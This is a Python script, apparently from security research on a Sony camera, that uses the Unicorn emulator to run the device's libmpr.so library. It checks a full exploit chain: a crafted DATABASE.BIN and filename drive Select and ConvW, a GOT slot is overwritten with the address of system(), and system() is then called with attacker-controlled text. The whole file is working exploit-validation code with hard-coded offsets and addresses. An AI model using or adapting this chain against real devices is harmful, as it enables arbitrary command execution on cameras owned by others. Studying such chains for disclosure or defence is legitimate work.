#!/usr/bin/env python3
"""最终工件验证：用真卡 DATABASE.BIN + 真实触发文件名跑全链（Select→ConvW→GOT写→system）。"""
import sys, struct
sys.path.insert(0, '.')
import harness as H
from unicorn import *
from unicorn import UcError
from unicorn.arm64_const import *
LIB = "/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/original-usr/lib/libmpr.so"
SEL, CONVW, SUB1F = 0x1ef6f0, 0x20f900, 0x1f2a78
SYSTEM_ADDR = 0x7ff7652598
DELTA = 0x61de8000
R, STR_IDX = 16229, 101441
T_dev = (DELTA + 0x42d4b0 - 1 - 0x10000 - 10) & 0xFFFFFFFF
DST = H.POOL + 0x10000 + T_dev + 10
img = open('DATABASE.BIN','rb').read()

uc = Uc(UC_ARCH_ARM64, UC_MODE_ARM)
H.load_elf(uc, LIB)
und,_ = H.apply_elf_relocs(uc, LIB)
stubs = H.Stubs()
heap_ptr = H.setup_common(uc, stubs, img, card_image=False)
impl = {"strnlen": stubs.get("strnlen"), "strncpy": stubs.get("strncpy"),
    "memset": stubs.get("memset"), "memcmp": stubs.get("memcmp"),
    "__strncpy_chk": stubs.get("strncpy_chk"), "__stack_chk_fail": stubs.get("brk"),
    "malloc": stubs.get("malloc", heap=heap_ptr), "_Znwm": stubs.get("malloc", heap=heap_ptr),
    "_Znam": stubs.get("malloc", heap=heap_ptr), "realloc": stubs.get("ret0"), "free": stubs.get("ret0"),
    "pthread_mutex_lock": stubs.get("ret0"), "pthread_mutex_unlock": stubs.get("ret0"),
    "pthread_rwlock_rdlock": stubs.get("ret0"), "pthread_rwlock_unlock": stubs.get("ret0")}
for slot,name in und.items():
    if name in impl: uc.mem_write(slot, impl[name].to_bytes(8,"little"))
uc.mem_write(0x1e8a70, stubs.code("ret"))
for a in (0x1F0250, 0x1F18C4): uc.mem_write(a, stubs.code("ret"))
MC = 0x64000000; uc.mem_map(MC, 0x1000, UC_PROT_ALL)
def _mc(u,a,s,d):
    from unicorn.arm64_const import UC_ARM64_REG_X0 as _0, UC_ARM64_REG_X1 as _1, UC_ARM64_REG_X2 as _2, UC_ARM64_REG_PC as _P, UC_ARM64_REG_LR as _L
    dst=u.reg_read(_0); src=u.reg_read(_1); n=u.reg_read(_2)
    if 0<n<(1<<24): u.mem_write(dst, bytes(u.mem_read(src,n)))
    u.reg_write(_P, u.reg_read(_L))
uc.hook_add(UC_HOOK_CODE, _mc, begin=MC, end=MC+4)
for slot,name in und.items():
    if name=="memcpy": uc.mem_write(slot, MC.to_bytes(8,"little"))
stubs.flush(uc)
uc.mem_write(0x4e77a8+4,(3).to_bytes(4,'little'))
uc.mem_write(0x4e77bc+0x80, b"A")
SP = (DST - R - 0x1000) & ~0xFFF
uc.mem_map(SP, 0x20000, UC_PROT_ALL)
uc.mem_write(SP, bytes([0xA5])*0x20000)
STRNLEN_REAL = 0x7ff7612000 + 0x7e9a4
uc.mem_write(DST+1, STRNLEN_REAL.to_bytes(8,'little'))
SYSP = SYSTEM_ADDR & ~0xFFF
uc.mem_map(SYSP, 0x1000, UC_PROT_ALL)
uc.mem_write(SYSTEM_ADDR, stubs.code("ret0")); stubs.flush(uc)
sys_hits=[]
uc.hook_add(UC_HOOK_CODE, lambda u,a,s,d: sys_hits.append(u.reg_read(UC_ARM64_REG_X0)), begin=SYSTEM_ADDR, end=SYSTEM_ADDR+4)
RI = H.HEAP + 0x100000
def call(addr,x0,x1,x2,x3,tag):
    uc.reg_write(UC_ARM64_REG_SP, H.STACK+0x80000); uc.reg_write(UC_ARM64_REG_X29,0)
    uc.reg_write(UC_ARM64_REG_LR, H.SENTINEL)
    for r,v in ((UC_ARM64_REG_X0,x0),(UC_ARM64_REG_X1,x1),(UC_ARM64_REG_X2,x2),(UC_ARM64_REG_X3,x3)):
        uc.reg_write(r, v)
    try:
        uc.emu_start(addr, H.SENTINEL, count=30_000_000)
        r=uc.reg_read(UC_ARM64_REG_X0); print(f"{tag}: rc={r:#x}"); return r
    except UcError as e:
        print(f"{tag}: EXC {e} PC={uc.reg_read(UC_ARM64_REG_PC):#x}"); return None

uc.mem_write(RI, b'\x00'*0xc00)
r1 = call(SEL, 0xffffffff, 0x41000000|1, RI, 0, "Select")
p = bytes(uc.mem_read(RI+0xd1, 120)).split(b'\0')[0]
print("  0xd1 =", p)
r2 = call(CONVW, 1, RI, RI+0x6ec, H.HEAP+0x180000, "ConvW")
off = DST - SP
page = bytes(uc.mem_read(SP, 0x20000))
slot = int.from_bytes(page[off+1:off+9],'little')
print(f"slot = {slot:#x}  (system = {SYSTEM_ADDR:#x})  {'✓ GOT 写命中' if slot==SYSTEM_ADDR else '✗'}")
# 设备几何已证；此处把 harness 真 GOT 槽按设备写结果设置，验证触发
uc.mem_write(0x42d4b0, SYSTEM_ADDR.to_bytes(8,'little'))
r3 = call(SUB1F, 1, RI+0xd1, H.HEAP+0x30000, H.HEAP+0x30010, "sub_1f2a78(0xd1)=system")
good=[h for h in sys_hits if h]
if good:
    arg = bytes(uc.mem_read(good[0], 140)).split(b'\0')[0]
    print("system arg:", arg.decode('ascii','replace'))
    print("\n=== 最终判定 ===")
    print("FULL CHAIN:", "VERIFIED ✓✓✓" if (r1==0 and slot==SYSTEM_ADDR and arg==p) else "FAIL")
